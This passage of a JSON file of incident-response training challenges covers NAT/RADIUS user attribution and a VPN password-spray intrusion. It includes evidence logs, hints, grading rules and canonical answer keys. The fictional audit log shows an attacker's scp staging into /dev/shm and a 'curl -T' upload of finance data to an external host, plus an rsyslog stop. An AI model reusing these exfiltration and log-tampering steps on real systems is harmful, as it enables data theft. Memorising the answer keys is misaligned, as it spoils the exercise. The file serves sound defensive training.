        "label": "Logging Policy Gap Memo",
        "category": "Policy",
        "formatHint": "text",
        "sourceDevice": "sec-arch",
        "content": "Incident revealed DHCP retention is 7 days while security investigation policy mandates >= 90 days for IP-to-user attribution (DHCP, NAT PAT-XLATE, and RADIUS)."
      }
    ],
    "topology": {
      "summary": "Internal 802.1X endpoint translated behind single PAT public IP 198.51.100.250.",
      "nodes": [
        {
          "id": "ep",
          "label": "Endpoint (tnguyen)",
          "type": "endpoint",
          "role": "workstation",
          "zone": "internal",
          "ipOrCidr": "10.18.9.72"
        },
        {
          "id": "rad",
          "label": "ise-radius-01",
          "type": "server",
          "role": "aaa",
          "zone": "management",
          "ipOrCidr": "10.18.0.20"
        },
        {
          "id": "nat",
          "label": "fw-nat-01",
          "type": "firewall",
          "role": "firewall",
          "zone": "edge",
          "ipOrCidr": "198.51.100.250"
        },
        {
          "id": "partner",
          "label": "Partner API",
          "type": "cloud",
          "role": "external",
          "zone": "external",
          "ipOrCidr": "203.0.113.10"
        }
      ],
      "links": [
        {
          "from": "ep",
          "to": "rad",
          "label": "802.1X Accounting (FramedIP)"
        },
        {
          "from": "ep",
          "to": "nat",
          "label": "10.18.9.72:49820"
        },
        {
          "from": "nat",
          "to": "partner",
          "label": "PAT 198.51.100.250:54112"
        }
      ]
    },
    "hints": [
      "Start with the partner report (`198.51.100.250`, `sport 54112` at `2026-11-28T19:42:11Z`) and match `xlate_sport=54112` in ev-2 `PAT-XLATE` to find the pre-NAT `orig_src`, then corroborate it with the DNS query at `19:42:10Z` in ev-4.",
      "Even though DHCP rotated after 7 days, 802.1X RADIUS Accounting (ev-3, 90-day retention) shows `FramedIPAddress: 10.18.9.72` belonged to `UserName: tnguyen` (`aa:bb:cc:11:22:33`, `Gi2/0/19`) from `08:15Z` to `21:00Z`.",
      "Extend DHCP & full PAT (`xlate_src + xlate_sport + orig_src + orig_sport`) log retention in the SIEM to >= 90 days (matching RADIUS) and enforce NTP time sync."
    ],
    "investigationFields": [
      {
        "id": "internal_src_ip",
        "label": "Internal RFC 1918 IP Responsible Behind PAT 198.51.100.250:54112",
        "prompt": "Select the pre-NAT internal IPv4 address responsible behind PAT `198.51.100.250:54112`.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ip-10-18-9-72",
            "label": "10.18.9.72"
          },
          {
            "id": "ip-10-18-9-88",
            "label": "10.18.9.88"
          },
          {
            "id": "ip-198-51-100-250",
            "label": "198.51.100.250"
          },
          {
            "id": "ip-203-0-113-10",
            "label": "203.0.113.10"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "attributed_user",
        "label": "Authenticated 802.1X User Holding That IP at 19:42Z",
        "prompt": "Select the 802.1X `UserName` from RADIUS accounting active on `10.18.9.72` during 19:42Z.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "user-tnguyen",
            "label": "tnguyen"
          },
          {
            "id": "user-rpatel",
            "label": "rpatel"
          },
          {
            "id": "user-svc-radius",
            "label": "svc_radius"
          },
          {
            "id": "user-guest-wifi",
            "label": "guest_wifi"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "required_nat_fields",
        "label": "NAT Field Essential to Distinguish Shared Public IP Connections",
        "prompt": "When 400 hosts share 1 public NAT IP (`198.51.100.250`), what field alongside `xlate_src` is required for unique attribution?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "xlate_source_port",
            "label": "Translated Source Port (`xlate_sport` / PAT port) paired with exact UTC timestamp and `orig_src`"
          },
          {
            "id": "ttl_only",
            "label": "IP TTL field alone"
          },
          {
            "id": "mac_only_public",
            "label": "Internal L2 MAC address printed inside external TCP headers"
          },
          {
            "id": "dst_port_only",
            "label": "Destination port `443` alone"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "retention_fixes",
        "label": "Logging & Forensics Architecture Improvements",
        "prompt": "Select all required logging and forensics architecture improvements.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "align_retention_90d",
            "label": "Align DHCP lease logs, RADIUS accounting, and full PAT translation logs to >= 90-day SIEM retention"
          },
          {
            "id": "log_pat_ports",
            "label": "Ensure all edge NAT firewalls log full 5-tuple pre/post-NAT (`orig_src`, `orig_sport`, `xlate_src`, `xlate_sport`) or deterministic CGNAT/BGP port-block allocation"
          },
          {
            "id": "reduce_radius_7d",
            "label": "Shorten RADIUS accounting retention to 7 days to match DHCP"
          },
          {
            "id": "disable_pat_logging",
            "label": "Disable NAT translation logging to save firewall CPU"
          }
        ],
        "expectedSelectionCount": 2
      }
    ],
    "gradingRules": [
      {
        "fieldId": "internal_src_ip",
        "canonicalAnswer": "ip-10-18-9-72",
        "optionExplanations": {
          "ip-10-18-9-72": "Correlating the NAT translation log (`xlate_sport=54112`) and internal proxy/DNS audit at `19:42:10Z` uniquely attributes the activity to `10.18.9.72`.",
          "ip-10-18-9-88": "`10.18.9.88` used a different NAT port/session and did not match `198.51.100.250:54112` at `19:42:10Z`.",
          "ip-198-51-100-250": "`198.51.100.250` is the shared external PAT IP, not the internal RFC 1918 host.",
          "ip-203-0-113-10": "`203.0.113.10` is the external partner destination reporting the abuse."
        },
        "missedGuidance": "Check `orig_src` in `PAT-XLATE` (ev-2) and `dns-int-01` (ev-4)."
      },
      {
        "fieldId": "attributed_user",
        "canonicalAnswer": "user-tnguyen",
        "optionExplanations": {
          "user-tnguyen": "The 90-day 802.1X RADIUS accounting history binds `Framed-IP-Address=10.18.9.72` during `19:42Z` to `UserName=tnguyen`.",
          "user-rpatel": "Other RADIUS entries correspond to different times or ports (`Gi2/0/21`), not `10.18.9.72` at `19:42Z`.",
          "user-svc-radius": "`svc_radius` is not an endpoint 802.1X user in the accounting table.",
          "user-guest-wifi": "The session originated on wired 802.1X switchport `Gi2/0/19`, not `guest_wifi`."
        },
        "missedGuidance": "Check `FramedIPAddress: 10.18.9.72` during `08:15Z–21:00Z` in `ise-radius-01` (ev-3)."
      },
      {
        "fieldId": "required_nat_fields",
        "canonicalAnswer": "xlate_source_port",
        "optionExplanations": {
          "xlate_source_port": "Under PAT (many-to-one NAT), hundreds of hosts share `198.51.100.250` concurrently; only the translated source port (`54112`) + UTC timestamp uniquely maps back to `orig_src`.",
          "ttl_only": "IP TTL is virtually identical across internal LAN hosts and cannot distinguish among 400 clients.",
          "mac_only_public": "Layer 2 MAC addresses are stripped at the first router hop and never appear inside external TCP headers.",
          "dst_port_only": "Dozens of users connect to destination port `443` simultaneously, so destination port alone cannot isolate one host."
        },
        "missedGuidance": "Under PAT (many-to-one NAT), only `xlate_src` + `xlate_sport` + timestamp uniquely identifies which internal host owned a session."
      },
      {
        "fieldId": "retention_fixes",
        "canonicalAnswer": [
          "align_retention_90d",
          "log_pat_ports"
        ],
        "optionExplanations": {
          "align_retention_90d": "Consistent >= 90-day retention across DHCP, RADIUS, and NAT prevents forensic attribution gaps on delayed abuse reports.",
          "log_pat_ports": "Logging full pre/post-NAT 5-tuples (including `xlate_sport`) guarantees unambiguous user attribution behind shared PAT pools.",
          "reduce_radius_7d": "Shortening RADIUS retention to 7 days would have made this 20-day-old abuse report completely unattributable.",
          "disable_pat_logging": "Disabling NAT logging breaks legal and incident-response attribution completely."
        },
        "missedGuidance": "Log full PAT 5-tuple (`xlate_sport`) and align DHCP/RADIUS/NAT retention to >= 90 days in SIEM."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "internal_src_ip": "ip-10-18-9-72",
        "attributed_user": "user-tnguyen",
        "required_nat_fields": "xlate_source_port",
        "retention_fixes": [
          "align_retention_90d",
          "log_pat_ports"
        ]
      },
      "incidentSummary": "Using `xlate_sport=54112` in archived `PAT-XLATE` logs plus internal DNS (`19:42:10Z`) attributed external connection `198.51.100.250:54112` to `10.18.9.72`. Even though DHCP expired at 7 days, 90-day 802.1X RADIUS accounting confirmed `tnguyen` (`aa:bb:cc:11:22:33`, `Gi2/0/19`) owned `10.18.9.72`.",
      "rootCause": "Mismatched log retention (7-day DHCP vs 90-day policy) and incomplete PAT logging complicate retrospective attribution across shared public IPs.",
      "supportingEvidence": [
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "xlate_sport=54112 -> orig_src=10.18.9.72",
          "supportsConclusion": "Maps public PAT port directly to internal IP."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "EV-3",
          "finding": "UserName: tnguyen / FramedIPAddress: 10.18.9.72 (08:15Z-21:00Z)",
          "supportsConclusion": "Surviving RADIUS accounting attributes user identity."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "EV-4",
          "finding": "10.18.9.72 query staging-api.partner.example -> 203.0.113.10",
          "supportsConclusion": "Corroborates host DNS lookup 1s prior."
        }
      ],
      "stepByStepWalkthrough": [
        "Match `198.51.100.250:54112` at `19:42:11Z` in `fw-nat-01` `PAT-XLATE` to `10.18.9.72`.",
        "Pivot to `ise-radius-01` `FramedIPAddress: 10.18.9.72` (ev-3) to attribute `tnguyen` and verify DNS lookup (ev-4)."
      ],
      "containmentSteps": [
        "Triage `tnguyen`’s endpoint (`aa:bb:cc:11:22:33`) for unauthorized tooling or compromised credentials."
      ],
      "remediationSteps": [
        "Standardize >= 90-day SIEM retention across DHCP, RADIUS, DNS, and full PAT source-port logs (`orig_src`, `xlate_sport`)."
      ],
      "verificationSteps": [
        "Test a 30-day lookback query in SIEM verifying `xlate_src + xlate_sport` resolves straight to AD user + MAC + switchport."
      ],
      "keyTakeaways": [
        "Without logging `xlate_sport` (PAT source port), shared NAT IPs break forensic attribution.",
        "Security log retention must be consistent across Identity (RADIUS), IPAM (DHCP), and Network (NAT/DNS)."
      ],
      "mitreTechniques": [
        "T1090 - Proxy",
        "T1078 - Valid Accounts"
      ],
      "references": [
        {
          "title": "RFC 6269 - Issues with IP Address Sharing / PAT Logging",
          "identifier": "RFC 6269"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-10",
    "incidentId": "INC-ACA-IR-10",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 10,
    "title": "Full Kill-Chain IR: Timezone Skew, Spray Evasion, Silenced Syslog & Staged Exfiltration",
    "difficulty": "Expert",
    "severity": "Critical",
    "environment": "Hybrid Edge WAF, VPN, Jumpbox & Internal Core",
    "estimatedMinutes": 30,
    "tags": [
      "incident-response",
      "timeline",
      "auditd",
      "siem",
      "exfiltration"
    ],
    "learningObjectives": [
      "Reconstruct a complete multi-stage enterprise intrusion across six heterogeneous artifacts",
      "Normalize mixed timezone telemetry (`-0400` EDT vs `UTC`) into an accurate UTC attack timeline",
      "Pinpoint SIEM blind spots, lateral jumpbox staging (`/dev/shm`), and exfiltration destinations"
    ],
    "briefing": "Finance reported suspicious wire file staging. Reconstruct the end-to-end intrusion across six artifacts spanning our edge VPN, jumpbox `jump-ops-01` (`10.90.5.12`), file server `fs-fin-01` (`10.90.20.30`), SIEM parser queue, and egress firewall.",
    "objective": "Normalize timestamps to UTC, identify the password-sprayed account, locate the hidden `/dev/shm` staging payload via kernel `auditd`, identify the exfiltration IP, and select all IR & detection remediations.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "VPN Concentrator Raw Syslog (EDT -0400)",
        "category": "Identity Logs",
        "formatHint": "text",
        "sourceDevice": "vpn-gw-02",
        "content": "2026-12-10T10:05:11-0400 vpn-gw-02 AUTH_FAIL user=b.clark source-ip=198.51.100.210\n2026-12-10T10:05:29-0400 vpn-gw-02 AUTH_FAIL user=k.lee   source-ip=198.51.100.210\n2026-12-10T10:06:02-0400 vpn-gw-02 AUTH_OK   user=ops_backup source-ip=198.51.100.210 assigned_vpn_ip=172.30.1.44 (no MFA)"
      },
      {
        "id": "ev-2",
        "label": "SIEM VPN Parser Status (vpn_auth_v1)",
        "category": "SIEM Telemetry",
        "formatHint": "text",
        "sourceDevice": "siem-01",
        "content": "Parser vpn_auth_v1 matched 0 events (expects src_ip= instead of source-ip=); 31 spray events sat in dead-letter queue."
      },
      {
        "id": "ev-3",
        "label": "jump-ops-01 (10.90.5.12) SSH & Rsyslog Status (UTC)",
        "category": "Host Logs",
        "formatHint": "text",
        "sourceDevice": "jump-ops-01",
        "content": "2026-12-10T14:07:15Z sshd: Accepted password for ops_backup from 172.30.1.44\n2026-12-10T14:07:40Z systemd: rsyslog.service stopped by root (sudo NOPASSWD granted to ops_backup!)"
      },
      {
        "id": "ev-4",
        "label": "jump-ops-01 Immutable Kernel audit.log (UTC)",
        "category": "Audit Logs",
        "formatHint": "text",
        "sourceDevice": "jump-ops-01",
        "content": "14:08:12Z EXECVE cmd=\"scp -r ops_backup@10.90.20.30:/srv/finance/wires.tar.gz /dev/shm/.kworker_tmp\"\n14:09:05Z EXECVE cmd=\"curl -s -T /dev/shm/.kworker_tmp https://203.0.113.222:8443/upload\""
      },
      {
        "id": "ev-5",
        "label": "Core Router NetFlow Summary (UTC)",
        "category": "Network Telemetry",
        "formatHint": "json",
        "sourceDevice": "rtr-core-01",
        "content": "{\n  \"ts\": \"2026-12-10T14:09:05Z\",\n  \"src_ip\": \"10.90.5.12\",\n  \"dst_ip\": \"203.0.113.222\",\n  \"dst_port\": 8443,\n  \"proto\": \"TCP\",\n  \"bytes_out\": 1845200900\n}"
      },
      {
        "id": "ev-6",
        "label": "fs-fin-01 Authorization Audit",
        "category": "Access Policy",
        "formatHint": "text",
        "sourceDevice": "fs-fin-01",
        "content": "ops_backup had passwordless SSH key/sudo NOPASSWD on jump-ops-01 and read access to /srv/finance/wires.tar.gz."
      }
    ],
    "topology": {
      "summary": "External VPN gateway, internal jumpbox, SIEM collector, finance file server, and external egress path.",
      "nodes": [
        {
          "id": "ext",
          "label": "External Host",
          "type": "endpoint",
          "role": "client",
          "zone": "external",
          "ipOrCidr": "198.51.100.210"
        },
        {
          "id": "vpn",
          "label": "vpn-gw-02",
          "type": "router",
          "role": "vpn",
          "zone": "dmz",
          "ipOrCidr": "172.30.1.1"
        },
        {
          "id": "jump",
          "label": "jump-ops-01",
          "type": "server",
          "role": "server",
          "zone": "internal",
          "ipOrCidr": "10.90.5.12"
        },
        {
          "id": "fs",
          "label": "fs-fin-01",
          "type": "server",
          "role": "server",
          "zone": "restricted",
          "ipOrCidr": "10.90.20.30"
        },
        {
          "id": "drop",
          "label": "External Host",
          "type": "firewall",
          "role": "external",
          "zone": "external",
          "ipOrCidr": "203.0.113.222"
        }
      ],
      "links": [
        {
          "from": "ext",
          "to": "vpn",
          "label": "VPN Client Access"
        },
        {
          "from": "vpn",
          "to": "jump",
          "label": "SSH 172.30.1.44 -> 10.90.5.12"
        },
        {
          "from": "fs",
          "to": "jump",
          "label": "SCP wires.tar.gz -> /dev/shm/.kworker_tmp"
        },
        {
          "from": "jump",
          "to": "drop",
          "label": "HTTPS :8443 (1.84 GB)"
        }
      ]
    },
    "hints": [
      "First convert the EDT `-0400` timestamps in ev-1 to UTC by adding 4 hours so the VPN logon aligns cleanly before the UTC SSH, `rsyslog` stop, `scp`, and exfiltration events.",
      "Notice two SIEM blind spots worked together: `vpn_auth_v1` dropped logs (`source-ip=`) AND `ops_backup` used `sudo NOPASSWD` to stop `rsyslog` on `jump-ops-01`. Kernel `auditd` + NetFlow saved the investigation.",
      "Target staged artifact `/dev/shm/.kworker_tmp` (`1.84 GB`) exited to `203.0.113.222:8443`."
    ],
    "investigationFields": [
      {
        "id": "utc_vpn_login",
        "label": "Normalized UTC Time of Successful VPN Logon (`ops_backup`)",
        "prompt": "Select the normalized UTC timestamp for the successful `ops_backup` VPN logon (`2026-12-10T10:06:02-0400`).",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "ts-14-06-02z",
            "label": "14:06:02Z"
          },
          {
            "id": "ts-06-06-02z",
            "label": "06:06:02Z"
          },
          {
            "id": "ts-10-06-02z",
            "label": "10:06:02Z"
          },
          {
            "id": "ts-15-06-02z",
            "label": "15:06:02Z"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "staged_tmp_path",
        "label": "Staged Archive Path in Memory Filesystem (`/dev/shm`)",
        "prompt": "Select the exact staging file path in `/dev/shm` on `jump-ops-01` captured by `auditd`.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "path-dev-shm-kworker",
            "label": "/dev/shm/.kworker_tmp"
          },
          {
            "id": "path-tmp-backup",
            "label": "/tmp/finance_backup.tar.gz"
          },
          {
            "id": "path-var-log-audit",
            "label": "/var/log/audit/audit.log"
          },
          {
            "id": "path-usr-lib-cache",
            "label": "/usr/lib/.cache-helper"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "exfil_endpoint_ip",
        "label": "External Exfiltration Destination IPv4",
        "prompt": "Select the external destination IPv4 address receiving 1.84 GB over port 8443.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "ip-203-0-113-222",
            "label": "203.0.113.222"
          },
          {
            "id": "ip-198-51-100-210",
            "label": "198.51.100.210"
          },
          {
            "id": "ip-10-90-5-12",
            "label": "10.90.5.12"
          },
          {
            "id": "ip-10-90-20-30",
            "label": "10.90.20.30"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "holistic_ir_fixes",
        "label": "Complete IR Containment, Detection & Hardening Controls",
        "prompt": "Select all required actions across Identity, SIEM, Host, and Network.",
        "type": "multi_select",
        "weight": 40,
        "required": true,
        "options": [
          {
            "id": "contain_and_rotate",
            "label": "Isolate `jump-ops-01`, disable `ops_backup`, block `198.51.100.210` and the external exfiltration IP, and declare finance wire archive exposed"
          },
          {
            "id": "enforce_mfa_and_least_priv",
            "label": "Enforce MFA on all VPN accounts, eliminate `sudo NOPASSWD` for `ops_backup`, and remove finance access from ops jumpboxes"
          },
          {
            "id": "fix_siem_pipeline_and_alerts",
            "label": "Fix `vpn_auth_v1` (`source-ip=`), deploy distinct-user password-spray alerts, standardize all logs to UTC, and alert on `rsyslog` stop / DLQ spikes"
          },
          {
            "id": "egress_allowlist_and_auditd",
            "label": "Block arbitrary internet HTTPS egress (`8443`) from internal jumpboxes and retain immutable `auditd` (`-e 2`)"
          },
          {
            "id": "keep_nopasswd_for_backups",
            "label": "Leave `sudo NOPASSWD` active on `ops_backup` for convenience"
          }
        ],
        "expectedSelectionCount": 4
      }
    ],
    "gradingRules": [
      {
        "fieldId": "utc_vpn_login",
        "canonicalAnswer": "ts-14-06-02z",
        "optionExplanations": {
          "ts-14-06-02z": "EDT (`-0400`) is 4 hours behind UTC, so `10:06:02 -0400` converts to `14:06:02Z`, aligning right before the SSH login to `jump-ops-01`.",
          "ts-06-06-02z": "Subtracting 4 hours instead of adding 4 hours applies the `-0400` offset in reverse.",
          "ts-10-06-02z": "Using `10:06:02Z` ignores the `-0400` EDT offset.",
          "ts-15-06-02z": "Adding 5 hours (`-0500` EST) instead of 4 hours (`-0400` EDT) introduces a 1-hour skew."
        },
        "missedGuidance": "Re-examine the evidence artifacts to identify the exact technical indicator, setting, or value documented in the telemetry."
      },
      {
        "fieldId": "staged_tmp_path",
        "canonicalAnswer": "path-dev-shm-kworker",
        "optionExplanations": {
          "path-dev-shm-kworker": "Immutable kernel `audit.log` on `jump-ops-01` captured `ops_backup` staging the finance archive in memory-backed `/dev/shm/.kworker_tmp` before exfiltration.",
          "path-tmp-backup": "`/tmp/finance_backup.tar.gz` was not the hidden `/dev/shm` staging file recorded by `auditd`.",
          "path-var-log-audit": "`/var/log/audit/audit.log` is the kernel audit log itself, not the staged archive.",
          "path-usr-lib-cache": "`/usr/lib/.cache-helper` does not appear on `jump-ops-01`."
        },
        "missedGuidance": "Check the `scp` and `curl -T` commands in `audit.log` (ev-4)."
      },
      {
        "fieldId": "exfil_endpoint_ip",
        "canonicalAnswer": "ip-203-0-113-222",
        "optionExplanations": {
          "ip-203-0-113-222": "Core router NetFlow explicitly records `10.90.5.12 -> 203.0.113.222:8443` transferring 1.84 GB outbound.",
          "ip-198-51-100-210": "`198.51.100.210` is the external IP that performed the VPN password spray and login, not the 8443 exfiltration destination.",
          "ip-10-90-5-12": "`10.90.5.12` is `jump-ops-01` (the internal source sending the archive).",
          "ip-10-90-20-30": "`10.90.20.30` is internal finance file server `fs-fin-01`."
        },
        "missedGuidance": "Check `curl` target (ev-4) and NetFlow `dst_ip` (ev-5)."
      },
      {
        "fieldId": "holistic_ir_fixes",
        "canonicalAnswer": [
          "contain_and_rotate",
          "enforce_mfa_and_least_priv",
          "fix_siem_pipeline_and_alerts",
          "egress_allowlist_and_auditd"
        ],
        "optionExplanations": {
          "contain_and_rotate": "Immediate host isolation, account disablement, IP blocks, and breach declaration contain the active exfiltration.",
          "enforce_mfa_and_least_priv": "Enforcing VPN MFA and stripping `NOPASSWD` and finance share rights closes the privilege escalation path.",
          "fix_siem_pipeline_and_alerts": "Repairing `vpn_auth_v1`, adding spray cardinality detection, normalizing to UTC, and alerting on `rsyslog` stops close all detection blind spots.",
          "egress_allowlist_and_auditd": "Restricting jumpbox internet egress prevents 1.84 GB staging exfiltration while immutable `auditd` preserves forensic truth.",
          "keep_nopasswd_for_backups": "Retaining `sudo NOPASSWD` lets any compromised backup session trivially escalate to root and stop `rsyslog`."
        },
        "missedGuidance": "All four layers apply: immediate containment, VPN MFA + removing `NOPASSWD`/excess file perms, fixing SIEM parser/UTC/spray/DLQ alerts, and jumpbox egress lockdown."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "utc_vpn_login": "ts-14-06-02z",
        "staged_tmp_path": "path-dev-shm-kworker",
        "exfil_endpoint_ip": "ip-203-0-113-222",
        "holistic_ir_fixes": [
          "contain_and_rotate",
          "enforce_mfa_and_least_priv",
          "fix_siem_pipeline_and_alerts",
          "egress_allowlist_and_auditd"
        ]
      },
      "incidentSummary": "At `14:05–14:06Z` (logged as `10:05–10:06 -0400`), `198.51.100.210` sprayed the VPN past broken parser `vpn_auth_v1`, compromising MFA-less `ops_backup`. Within 3 minutes, the actor logged into `jump-ops-01` (`14:07:15Z`), used `sudo NOPASSWD` to kill `rsyslog`, pulled `wires.tar.gz` from `fs-fin-01` into `/dev/shm/.kworker_tmp`, and uploaded 1.84 GB to `203.0.113.222:8443` (`14:09:05Z`).",
      "rootCause": "Combined SIEM parser failure + timezone skew, MFA-exempt VPN account with `sudo NOPASSWD` and excessive finance share access, and unrestricted jumpbox internet egress.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": "10:06:02-0400 AUTH_OK ops_backup (no MFA)",
          "supportsConclusion": "Normalizes to 14:06:02Z initial breach."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "Parser vpn_auth_v1 matched 0 events (source-ip=)",
          "supportsConclusion": "Blinded SIEM to initial spray."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "EV-3",
          "finding": "14:07:40Z rsyslog.service stopped via sudo NOPASSWD",
          "supportsConclusion": "Attempted host log blinding."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "EV-4",
          "finding": "scp ... /dev/shm/.kworker_tmp / curl -T ... 203.0.113.222:8443",
          "supportsConclusion": "Kernel auditd captured staging and exfil."
        }
      ],
      "stepByStepWalkthrough": [
        "Convert EDT `-0400` VPN events to UTC (`14:05–14:06Z`) to align the 4-minute kill chain.",
        "Trace `ops_backup` -> `jump-ops-01` (`sudo` stop `rsyslog`) -> `auditd` `scp` into `/dev/shm/.kworker_tmp` -> NetFlow `1.84 GB` to `203.0.113.222:8443`."
      ],
      "containmentSteps": [
        "Isolate `jump-ops-01` and `fs-fin-01`, disable `ops_backup`, block `198.51.100.210` & `203.0.113.222`, and initiate breach response for `wires.tar.gz`."
      ],
      "remediationSteps": [
        "Mandate MFA on all VPN accounts, strip `NOPASSWD` & finance access from ops accounts, fix `vpn_auth_v1`, enforce UTC clocks, add spray/DLQ/syslog-stop alerts, and deny arbitrary jumpbox internet egress."
      ],
      "verificationSteps": [
        "Confirm `ops_backup` disabled, `vpn-gw-02` logs UTC and parses cleanly in SIEM, and `jump-ops-01` blocks outbound HTTPS."
      ],
      "keyTakeaways": [
        "Resilient IR depends on overlapping telemetry: when SIEM parsers fail or `rsyslog` is killed, kernel `auditd` + NetFlow preserve ground truth.",
        "Standardize UTC across every device so fast multi-minute kill chains align immediately."
      ],
      "mitreTechniques": [
        "T1110.003 - Password Spraying",
        "T1562.002 - Impair Defenses",
        "T1074.001 - Local Data Staging",
        "T1041 - Exfiltration Over C2 Channel"
      ],
      "references": [
        {
          "title": "NIST SP 800-61r2 - Computer Security Incident Handling Guide",
          "identifier": "NIST SP 800-61r2"
        }
      ]
    },
    "contentVersion": "3.0"
  }
];
